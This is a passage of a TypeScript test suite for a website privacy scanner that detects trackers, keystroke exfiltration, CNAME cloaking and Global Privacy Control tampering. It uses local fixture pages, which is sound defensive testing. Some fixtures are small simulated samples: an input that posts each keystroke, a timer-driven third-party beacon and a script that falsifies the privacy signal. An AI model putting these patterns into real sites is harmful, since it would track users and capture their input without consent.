        (loss) => loss.detail === "policy-visit" || loss.detail === "policy-link-candidates"
      ),
      false,
      "a classified interstitial deliberately suppresses the vendor policy without claiming policy loss"
    );

    const zillow = await scanSiteWithMeasurement(
      {
        url: "http://zillow-error.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      options
    );
    assert.equal(zillow.result.summary.status, 403);
    assert.deepEqual(zillow.measurement.measurement.detectors["privacy-policy"], {
      version: "policy-text-cross-check@17",
      status: "skipped",
      reason: "load-failed"
    });
    assert.equal(
      zillow.measurement.measurement.qualityFacts.captureLoss.some(
        (loss) => loss.detail === "policy-visit" || loss.detail === "policy-link-candidates"
      ),
      false,
      "Zillow-style error pages stay silent even when their policy-link candidates hit the cap"
    );
    assert.equal(zillow.result.warnings.includes(POLICY_LINK_SEARCH_INCOMPLETE_WARNING), false);

    const policyCap = await scanSiteWithMeasurement(
      {
        url: "http://policy-cap.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      options
    );
    assert.deepEqual(policyCap.measurement.measurement.detectors["privacy-policy"], {
      version: "policy-text-cross-check@17",
      status: "skipped",
      reason: "evidence-cap-reached"
    });
    assert.equal(
      policyCap.measurement.measurement.qualityFacts.captureLoss.some(
        (loss) =>
          loss.family === "detector-output" &&
          loss.phaseId === null &&
          loss.kind === "truncated" &&
          loss.detail === "policy-link-candidates"
      ),
      true
    );
    assert.equal(
      policyCap.measurement.measurement.qualityFacts.captureLoss.some(
        (loss) => loss.detail === "policy-visit"
      ),
      false
    );
    // Beside that loss, the line v1 readers take it from.
    assert.equal(policyCap.result.warnings.includes(POLICY_LINK_SEARCH_INCOMPLETE_WARNING), true);

    const legitimate = await scanSiteWithMeasurement(
      {
        url: "http://sparse-legitimate.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      options
    );
    assert.equal(legitimate.result.summary.status, 200);
    assert.equal(legitimate.result.summary.totalRequests, 1);
    assert.equal(legitimate.measurement.measurement.qualityFacts.botWallTitleMatched, false);
    assert.equal(
      legitimate.result.warnings.includes(SUSPECTED_CHALLENGE_OR_SOFT_BLOCK_WARNING),
      false,
      "request sparsity alone must not invalidate an ordinary page"
    );

    const unavailable = await scanSiteWithMeasurement(
      {
        url: "http://collector-unavailable.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "accept-all"
      },
      { ...options, forceMissingPageSubjectCollectorForTests: true }
    );
    assert.equal(unavailable.result.summary.status, 200);
    assert.equal(unavailable.result.warnings.includes(PAGE_SUBJECT_UNVERIFIED_WARNING), true);
    assert.equal(unavailable.result.consentInteraction, undefined);
    assert.equal(unavailable.measurement.measurement.qualityFacts.botWallTitleMatched, false);
    assert.equal(
      unavailable.measurement.measurement.qualityFacts.captureLoss.some(
        (loss) =>
          loss.family === "detector-output" &&
          loss.kind === "dropped" &&
          loss.detail === PAGE_SUBJECT_CAPTURE_LOSS_DETAIL
      ),
      true
    );
    assert.deepEqual(unavailable.measurement.measurement.detectors["consent-banner"], {
      version: "consent-control-and-state@6",
      status: "skipped",
      reason: "load-failed"
    });
    assert.deepEqual(unavailable.measurement.measurement.detectors["keystroke-exfiltration"], {
      version: "synthetic-sentinel@7",
      status: "skipped",
      reason: "load-failed"
    });
    assert.deepEqual(unavailable.measurement.measurement.detectors["privacy-policy"], {
      version: "policy-text-cross-check@17",
      status: "skipped",
      reason: "load-failed"
    });
    assert.equal(
      unavailable.measurement.measurement.qualityFacts.captureLoss.some(
        (loss) =>
          loss.family === "detector-output" &&
          loss.phaseId === null &&
          loss.kind === "dropped" &&
          loss.detail === "policy-visit"
      ),
      true,
      "an unverified subject is not a silent failed-page exception"
    );
    assert.equal(upstreamHits.some((hit) => hit.endsWith("/privacy")), false);
    assert.equal(upstreamHits.some((hit) => hit.endsWith("/consent-click")), false);
    assert.equal(upstreamHits.some((hit) => hit.endsWith("/typed")), false);
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("the recorded HTTP status is the frozen subject's document after a script redirect", { timeout: 60_000 }, async () => {
  const upstreamHits: string[] = [];
  const policyText = "We collect information and use cookies for analytics and advertising. ".repeat(12);
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    const url = request.url ?? "/";
    upstreamHits.push(`${host}${url}`);
    const html = (status: number, body: string) => {
      response.writeHead(status, { "content-type": "text/html; charset=utf-8" });
      response.end(body);
    };

    if (url === "/privacy") {
      html(200, `<!doctype html><title>Privacy</title><h1>Privacy Policy</h1><p>${policyText}</p>`);
      return;
    }
    if (url === "/consent-click" || url === "/typed" || url === "/ping") {
      response.writeHead(204);
      response.end();
      return;
    }
    if (host === "status-script-block.example.com") {
      if (url === "/blocked") {
        // A neutral title and body: nothing but the status marks this page as
        // a refusal, so the status alone must fail the visit.
        html(403, `<!doctype html><title>Members area</title>
          <main>
            <p>This area is restricted.</p>
            <a href="/privacy">Privacy Policy</a>
            <button onclick="fetch('/consent-click')">Accept all</button>
            <input oninput="fetch('/typed', { method: 'POST' })">
          </main>`);
        return;
      }
      html(200, `<!doctype html><title>Loading</title><script>setTimeout(()=>location.replace("/blocked"),0)</script>`);
      return;
    }
    if (host === "spa-fallback.example.com") {
      // The static-host SPA fallback: the requested path answers 404 and
      // redirects to the app shell, which restores the path in place.
      if (url === "/deep/route") {
        html(404, `<!doctype html><title>Not found</title><script>setTimeout(()=>location.replace("/?p=/deep/route"),0)</script>`);
        return;
      }
      html(200, `<!doctype html><title>Deep route</title>
        <script>history.replaceState(null, "", "/deep/route")</script>
        <main><p>Ordinary application content.</p><a href="/privacy">Privacy Policy</a></main>`);
      return;
    }
    if (host === "nocontent-nav.example.com") {
      // A 204 navigation never commits, so the page stays on its 200 document.
      html(200, `<!doctype html><title>No content navigation</title>
        <main><p>Ordinary page.</p></main>
        <script>addEventListener("load", () => setTimeout(() => { location.href = "/ping"; }, 100))</script>`);
      return;
    }
    html(500, "<!doctype html><title>Unexpected fixture host</title>");
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const options = {
    publicUrlAlreadyVerified: true,
    verifyPublicUrl: async () => undefined,
    resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 as const }],
    connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
    resolveCnameChain: async () => []
  };

  // The corrected status must survive publication: the r2 builder runs its
  // own semantic checks, and the reader's subject fact reads the status.
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  const publishedSubject = (visit: Awaited<ReturnType<typeof scanSiteWithMeasurement>>) =>
    buildReportFacts(
      viewFromV2(
        toPublicScanReportR2(
          buildRuntimeScanReportV2R2(visit, "public-api", {
            SITE_BEHAVIOR_LAB_BUILD_COMMIT: "a".repeat(40)
          } as NodeJS.ProcessEnv)
        ),
        2
      )
    ).display.subject;

  try {
    // 200 then 403: the block page is the subject, so the visit failed.
    const blocked = await scanSiteWithMeasurement(
      { url: "http://status-script-block.example.com/", device: "desktop", gpcEnabled: false, consentMode: "accept-all" },
      options
    );
    assert.ok(upstreamHits.includes("status-script-block.example.com/blocked"), "the script redirect reached the block page");
    assert.equal(blocked.result.summary.status, 403);
    assert.equal(blocked.measurement.measurement.qualityFacts.status, 403);
    assert.equal(
      blocked.result.warnings.includes("The page returned HTTP 403; this report reflects an error or block page, not a normal load."),
      true
    );
    assert.equal(blocked.result.warnings.includes(SUSPECTED_CHALLENGE_OR_SOFT_BLOCK_WARNING), false);
    assert.equal(blocked.result.consentInteraction, undefined);
    assert.deepEqual(blocked.measurement.measurement.detectors["consent-banner"], {
      version: "consent-control-and-state@6",
      status: "skipped",
      reason: "load-failed"
    });
    assert.deepEqual(blocked.measurement.measurement.detectors["keystroke-exfiltration"], {
      version: "synthetic-sentinel@7",
      status: "skipped",
      reason: "load-failed"
    });
    assert.deepEqual(blocked.measurement.measurement.detectors["privacy-policy"], {
      version: "policy-text-cross-check@17",
      status: "skipped",
      reason: "load-failed"
    });
    assert.equal(upstreamHits.includes("status-script-block.example.com/privacy"), false);
    assert.equal(upstreamHits.includes("status-script-block.example.com/consent-click"), false);
    assert.equal(upstreamHits.includes("status-script-block.example.com/typed"), false);
    assert.deepEqual(
      { kind: publishedSubject(blocked).kind, status: publishedSubject(blocked).status },
      { kind: "http-error", status: 403 }
    );
    assert.equal(buildReportFacts(viewFromV1Report(blocked.result)).display.subject.kind, "http-error");

    // 404 then 200: the page the reader sees loaded normally, at the very URL
    // that first answered 404, so matching the subject by exact URL would
    // still pick the 404.
    const fallback = await scanSiteWithMeasurement(
      { url: "http://spa-fallback.example.com/deep/route", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      options
    );
    assert.ok(upstreamHits.includes("spa-fallback.example.com/?p=/deep/route"), "the script redirect reached the app shell");
    assert.equal(fallback.result.summary.status, 200);
    assert.equal(fallback.measurement.measurement.qualityFacts.status, 200);
    assert.equal(fallback.result.warnings.some((warning) => warning.startsWith("The page returned HTTP")), false);
    assert.equal(fallback.measurement.measurement.detectors["privacy-policy"].status, "complete");
    assert.equal(upstreamHits.includes("spa-fallback.example.com/privacy"), true);
    assert.deepEqual(
      { kind: publishedSubject(fallback).kind, status: publishedSubject(fallback).status },
      { kind: "requested-page", status: 200 }
    );
    assert.equal(buildReportFacts(viewFromV1Report(fallback.result)).display.subject.kind, "requested-page");

    // A 204 navigation is not a document the page shows.
    const nocontent = await scanSiteWithMeasurement(
      { url: "http://nocontent-nav.example.com/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      options
    );
    assert.ok(upstreamHits.includes("nocontent-nav.example.com/ping"), "the page navigated to the 204 endpoint");
    assert.equal(nocontent.result.summary.status, 200);
    assert.equal(nocontent.measurement.measurement.qualityFacts.status, 200);
  } finally {
    if (previousConsentVerification === undefined) {
      delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    } else {
      process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    }
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("scanSite stages live phase-aware readbacks while returning only v1", { timeout: 30_000 }, async () => {
  const receivedFinalGpcHeaders: Array<string | undefined> = [];
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0];
    if (host === "ads.example" || host?.startsWith("sub.")) {
      response.writeHead(200, { "content-type": "application/javascript" });
      response.end("void 0;");
      return;
    }
    if (host === "phase-collection.test") {
      const tamper = request.url?.includes("tamper=1") === true;
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end(
        `<!doctype html><title>Redirecting fixture</title><script>setTimeout(()=>location.replace("http://final-phase.test/${
          tamper ? "?tamper=1" : ""
        }"),0)</script>`
      );
      return;
    }
    if (request.url === "/" || request.url === "/?tamper=1") {
      receivedFinalGpcHeaders.push(request.headers["sec-gpc"] as string | undefined);
    }
    const tamper = request.url?.includes("tamper=1") === true;
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(
      `<!doctype html><title>Phase fixture</title>${
        tamper
          ? '<script>Object.defineProperty(navigator,"globalPrivacyControl",{configurable:true,get:()=>false});</script>'
          : ""
      }<script src="http://sub.final-phase.test/app.js"></script><script src="http://ads.example/pixel.js"></script><p>ok</p>`
    );
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const runFixture = (url: string) =>
      scanSiteWithMeasurement(
        { url, device: "desktop", gpcEnabled: true, consentMode: "observe" },
        {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => {
          throw new Error("synthetic CNAME resolver failure");
        }
        }
      );
    const { result, measurement: staged } = await runFixture("http://phase-collection.test/");

    assert.equal(result.schemaVersion, 1);
    assert.equal(Object.prototype.hasOwnProperty.call(result, "measurement"), false);
    assert.equal(Object.prototype.hasOwnProperty.call(result, "phases"), false);
    assert.equal(Object.prototype.hasOwnProperty.call(result, "verificationFacts"), false);
    assert.deepEqual(receivedFinalGpcHeaders, ["1"]);
    assert.deepEqual(staged.measurement.phases.map((phase) => phase.kind), ["passive-load", "active-probe"]);
    assert.equal(Object.keys(staged.measurement.detectors).length, 6);
    // A client-side redirect discarded the first document before readout.
    assert.equal(staged.measurement.detectors["fingerprint-heuristics"].status, "partial");
    assert.ok(result.warnings.includes(FINGERPRINT_OBSERVER_CAPTURE_LOSS_WARNING));
    assert.deepEqual(staged.measurement.detectors["keystroke-exfiltration"], {
      version: "synthetic-sentinel@7",
      status: "complete",
      phaseId: 1
    });
    assert.deepEqual(staged!.measurement.detectors["cname-uncloaking"], {
      version: "dns-cname-chain@6",
      status: "failed",
      reason: "scan-failed",
      phaseId: 0
    });
    // A failed detector must also censor its evidence family. Run quality is
    // derived from capture loss, not from detector status, so recording only
    // the status let a detector that never resolved anything be published, and
    // rendered, as complete evidence with no hedge anywhere in the report.
    assert.ok(
      staged!.measurement.qualityFacts.captureLoss.some(
        (loss) =>
          loss.family === "detector-output" && loss.kind === "dropped" && loss.detail === "cname-lookups"
      ),
      "a failed CNAME probe must censor detector-output evidence"
    );
    // v1's only record of the failure, where r2 withholds the claim.
    assert.equal(result.warnings.includes(CNAME_LOOKUP_FAILED_WARNING), true);
    assert.ok(staged!.evidence.requests.length > 0);
    assert.equal(staged!.evidence.requests.every((request) => Number.isInteger(request.phaseId)), true);
    assert.equal(staged!.evidence.requests[0].phaseId, 0);
    assert.deepEqual(staged!.verificationFacts.gpc, {
      method: "gpc-header-readback@1",
      header: "confirmed-present",
      jsSignal: "confirmed-true",
      observedOn: "first-party-navigation",
      phaseId: 0
    });
    assert.equal(staged!.verificationFacts.shields.engineLoaded, true);
    assert.equal(staged!.verificationFacts.shields.applied, false);
    assert.ok(staged!.verificationFacts.shields.requestsEvaluated > 0);
    assert.ok(staged!.verificationFacts.shields.requestsMatched > 0);
    assert.equal(staged!.verificationFacts.shields.requestsActuallyBlocked, 0);
    assert.equal(
      staged!.verificationFacts.shields.requestsMatched,
      staged!.evidence.requests.filter(
        (request) =>
          request.phaseId === staged!.verificationFacts.shields.phaseId && request.blockedByShields === true
      ).length
    );

    const tamperAttempt = (await runFixture("http://phase-collection.test/?tamper=1")).measurement;
    assert.deepEqual(tamperAttempt.verificationFacts.gpc, {
      method: "gpc-header-readback@1",
      header: "confirmed-present",
      jsSignal: "confirmed-true",
      observedOn: "first-party-navigation",
      phaseId: 0
    });
    assert.deepEqual(receivedFinalGpcHeaders, ["1", "1"]);

    const { result: cappedResult, measurement: capped } = await scanSiteWithMeasurement(
      { url: "http://final-phase.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => [],
        proxyTransactionLimitForTests: 1
      }
    );
    assert.equal(
      cappedResult.warnings.includes(
        "The scan stopped opening additional proxy requests after reaching its connection and target safety budget."
      ),
      true
    );
    assert.equal(
      capped!.measurement.qualityFacts.captureLoss.some(
        (loss) => loss.family === "requests" && loss.kind === "cap" && loss.detail === "proxy-traffic"
      ),
      true
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a request recorded before the Shields boundary but classified after it is not a boundary match", { timeout: 30_000 }, async () => {
  // Playwright emits the request event, which records the row, before it hands
  // the request to the route, which classifies it only after the per-host
  // public check. Two late matching scripts, each held on its own host check,
  // are therefore recorded but unclassified when the boundary is read. Counting
  // them against a denominator that never evaluated them publishes a match
  // count above the evaluated count, which the r2 evaluator refuses.
  const lateHosts = new Set(["ads.example", "adserver.example"]);
  const enteredLateHosts = new Set<string>();
  let markEntered!: () => void;
  const lateHostsEntered = new Promise<void>((resolve) => {
    markEntered = resolve;
  });
  let releaseLate!: () => void;
  const lateGate = new Promise<void>((resolve) => {
    releaseLate = resolve;
  });
  let hookCalls = 0;
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0];
    if (host !== undefined && lateHosts.has(host)) {
      response.writeHead(200, { "content-type": "application/javascript" });
      response.end("void 0;");
      return;
    }
    if (request.url === "/ok.png") {
      response.writeHead(200, { "content-type": "image/png" });
      response.end();
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end('<!doctype html><title>Shields boundary</title><img src="/ok.png"><p>ok</p>');
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      { url: "http://shields-boundary.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async (url) => {
          if (!lateHosts.has(url.hostname)) return;
          enteredLateHosts.add(url.hostname);
          if (enteredLateHosts.size === lateHosts.size) markEntered();
          await lateGate;
        },
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => [],
        beforePassiveShieldsBoundaryForTests: async (page) => {
          hookCalls += 1;
          await page.evaluate(() => {
            for (const src of ["http://ads.example/pixel.js", "http://adserver.example/pixel.js"]) {
              const script = document.createElement("script");
              script.src = src;
              document.head.append(script);
            }
          });
          // Both route handlers are now in flight, so both rows are recorded.
          // The release runs only after the synchronous boundary read. The
          // timer only bounds a failure, so a script that is never routed
          // fails the scan instead of hanging it.
          let enteredTimer: NodeJS.Timeout | undefined;
          try {
            await Promise.race([
              lateHostsEntered,
              new Promise<never>((_, reject) => {
                enteredTimer = setTimeout(
                  () => reject(new Error("a late script never reached its host check")),
                  10_000
                );
              })
            ]);
          } finally {
            clearTimeout(enteredTimer);
          }
          setImmediate(releaseLate);
        }
      }
    );

    assert.equal(hookCalls, 1);
    const shields = staged.verificationFacts.shields;
    const flaggedPassiveDomains = staged.evidence.requests
      .filter((request) => request.phaseId === shields.phaseId && request.blockedByShields === true)
      .map((request) => request.domain)
      .sort();
    // Both late matches stay retained as flagged passive-phase stragglers.
    assert.deepEqual(flaggedPassiveDomains, ["ads.example", "adserver.example"]);
    // Only the first-party image was classified by the boundary.
    assert.equal(shields.requestsEvaluated, 1);
    assert.equal(shields.requestsMatched, 0);
    assert.equal(shields.requestsMatched <= shields.requestsEvaluated, true);
    // v1 counts the final retained flags and does not move.
    assert.equal(result.summary.shieldsBlockedRequests, 2);
  } finally {
    releaseLate();
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a page whose renderer crashes after it loaded makes no report", { timeout: 60_000 }, async () => {
  // The page loads, is classified a normal document, and would go on to
  // contact a third party on a timer. Its renderer then dies. Every later
  // page-bound read degrades on its own and nothing records a requests or
  // cookies loss, so without the crash listener this visit returned an
  // ordinary result: one request, no third party, request and cookie evidence
  // complete, and every absence claim allowed. The control proves the fixture
  // really does contact the third party when the renderer lives.
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0];
    if (host === "later-tracker.test") {
      response.writeHead(200, { "content-type": "image/gif" });
      response.end();
      return;
    }
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(
      `<!doctype html><html><head><title>Shop home</title></head><body><h1>Shop</h1><p>${"Ordinary page text. ".repeat(20)}</p>` +
        '<script>let n = 0; setInterval(() => { new Image().src = "http://later-tracker.test/beat.gif?n=" + (n++); }, 400);</script>' +
        "</body></html>"
    );
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const visit = (crash: boolean) =>
    scanSiteWithMeasurement(
      { url: "http://crash-subject.test/", device: "desktop", gpcEnabled: false, consentMode: "observe" },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => [],
        ...(crash
          ? {
              beforePassiveShieldsBoundaryForTests: async (page: Page) => {
                const crashed = new Promise<void>((resolve) => page.once("crash", () => resolve()));
                const session = await page.context().newCDPSession(page);
                // Page.crash never answers: the renderer is gone before it can.
                void session.send("Page.crash").catch(() => undefined);
                let crashTimer: NodeJS.Timeout | undefined;
                try {
                  await Promise.race([
                    crashed,
                    new Promise<never>((_, reject) => {
                      crashTimer = setTimeout(() => reject(new Error("the renderer never reported its crash")), 10_000);
                    })
                  ]);
                } finally {
                  clearTimeout(crashTimer);
                }
              }
            }
          : {})
      }
    );

  try {
    const control = await visit(false);
    assert.ok(
      control.result.summary.thirdPartyRequests > 0,
      "control: the page contacts its third party while the renderer lives"
    );

    await assert.rejects(
      visit(true),
      (error: unknown) =>
        error instanceof PublicScanError &&
        error.message === PAGE_CRASHED_MESSAGE &&
        // Not 502: every 502 from this scanner is a navigation failure.
        error.status === 503 &&
        // The scanner cannot tell whose fault a dead renderer is.
        error.failureCause === undefined
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("keystroke candidate overflow records exact detector-output truncation", { timeout: 30_000 }, async () => {
  const upstream = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    response.end(`<!doctype html>
      <title>Input coverage fixture</title>
      <main>
        <p>Ordinary form rendering fixture.</p>
        ${Array.from(
          { length: MAX_PROBE_FIELD_CANDIDATES + 1 },
          (_, index) =>
            `<input type="text" name="field-${index}" autocomplete="off">`
        ).join("")}
      </main>`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { measurement } = await scanSiteWithMeasurement(
      {
        url: "http://keystroke-cap.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [
          { address: "93.184.216.34", family: 4 }
        ],
        connectProxyUpstreamForTests: () =>
          connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    const activePhase = measurement.measurement.phases.find(
      (phase) => phase.kind === "active-probe"
    );
    assert.ok(activePhase);
    assert.deepEqual(
      measurement.measurement.detectors["keystroke-exfiltration"],
      {
        version: "synthetic-sentinel@7",
        status: "partial",
        reason: "evidence-cap-reached",
        phaseId: activePhase.phaseId
      }
    );
    assert.deepEqual(
      measurement.measurement.qualityFacts.captureLoss.find(
        (loss) => loss.detail === "keystroke-probe-capture"
      ),
      {
        family: "detector-output",
        phaseId: activePhase.phaseId,
        kind: "truncated",
        // 65 fillable fields: 1 beyond the 64-candidate ceiling, plus the 56
        // the probe never examined because it stops after MAX_PROBE_FIELDS (8)
        // typed fields. This used to read 1, counting only the ceiling, so a
        // page with fewer than 64 but more than 8 fields recorded ZERO loss and
        // the detector reported `complete` -- publishing "no synthetic input
        // left this page" as a complete absence over fields never touched.
        count: MAX_PROBE_FIELD_CANDIDATES + 1 - MAX_PROBE_FIELDS,
        detail: "keystroke-probe-capture"
      }
    );
    assert.equal(
      measurement.measurement.qualityFacts.captureLoss.some(
        (loss) => loss.detail === "keystroke-probe"
      ),
      false
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("CNAME candidate overflow records detector-output loss instead of a complete negative", { timeout: 30_000 }, async () => {
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    if (host === "cname-cap.test") {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end(`<!doctype html><title>CNAME cap fixture</title><script>
        Promise.all(Array.from({ length: 11 }, (_, index) =>
          fetch("http://h" + index + ".cname-cap.test/pixel", { mode: "no-cors" })
        )).catch(() => undefined);
      </script>`);
      return;
    }
    response.writeHead(204);
    response.end();
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const resolvedHosts: string[] = [];

  try {
    const { result, measurement } = await scanSiteWithMeasurement(
      {
        url: "http://cname-cap.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async (host) => {
          resolvedHosts.push(host);
          return [];
        }
      }
    );

    assert.equal(resolvedHosts.length, 10);
    assert.equal(result.warnings.includes(CNAME_CANDIDATES_OMITTED_WARNING), true);
    assert.equal(result.warnings.includes(CNAME_LOOKUP_FAILED_WARNING), false, "no lookup failed");
    assert.deepEqual(measurement.measurement.detectors["cname-uncloaking"], {
      version: "dns-cname-chain@6",
      status: "partial",
      reason: "evidence-cap-reached",
      phaseId: 0
    });
    assert.deepEqual(
      measurement.measurement.qualityFacts.captureLoss.find(
        (loss) => loss.family === "detector-output" && loss.detail === "cname-lookups" && loss.kind === "cap"
      ),
      {
        family: "detector-output",
        phaseId: 0,
        kind: "cap",
        count: 1,
        detail: "cname-lookups"
      }
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("CNAME resolution does not let a filter-list match override a reviewed nontracking catalog role", { timeout: 20_000 }, async () => {
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    if (host === "cname-role.test") {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end(
        "<!doctype html><title>CNAME role fixture</title><script src='http://experiment.cname-role.test/asset.js'></script>"
      );
      return;
    }
    response.writeHead(200, { "content-type": "application/javascript" });
    response.end("globalThis.experimentLoaded = true");
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const resolvedHosts: string[] = [];

  try {
    const { result, measurement } = await scanSiteWithMeasurement(
      {
        url: "http://cname-role.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async (host) => {
          resolvedHosts.push(host);
          return host === "experiment.cname-role.test" ? ["ingest.sentry.io"] : [];
        }
      }
    );

    assert.deepEqual(resolvedHosts, ["experiment.cname-role.test"]);
    assert.deepEqual(result.cnameCloaks ?? [], []);
    assert.equal(
      result.warnings.some((warning) => warning.includes("CNAME alias for a third-party tracker")),
      false
    );
    assert.deepEqual(measurement.measurement.detectors["cname-uncloaking"], {
      version: "dns-cname-chain@6",
      status: "complete",
      phaseId: 0
    });
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

test("a CNAME lookup that fails beside a found cloak publishes a partial detector with the cloak kept", { timeout: 20_000 }, async () => {
  // One DNS failure beside a resolved cloak. The cloak is real evidence and
  // is kept on both wires; a detector recorded failed beside it is a report
  // the r2 evaluator refuses (evidence from a detector that reported no
  // activity), so the whole public scan failed instead of publishing.
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    if (host === "cname-split.com") {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end(
        "<!doctype html><title>CNAME split fixture</title>" +
          "<script src='http://metrics.cname-split.com/m.js'></script>" +
          "<script src='http://assets.cname-split.com/a.js'></script>"
      );
      return;
    }
    response.writeHead(200, { "content-type": "application/javascript" });
    response.end("globalThis.loaded = true");
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  const resolvedHosts: string[] = [];

  try {
    const visit = await scanSiteWithMeasurement(
      {
        url: "http://cname-split.com/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async (host) => {
          resolvedHosts.push(host);
          if (host === "assets.cname-split.com") throw new Error("synthetic CNAME resolver failure");
          return host === "metrics.cname-split.com" ? ["cname-split.sc.omtrdc.net"] : [];
        }
      }
    );
    const { result, measurement } = visit;

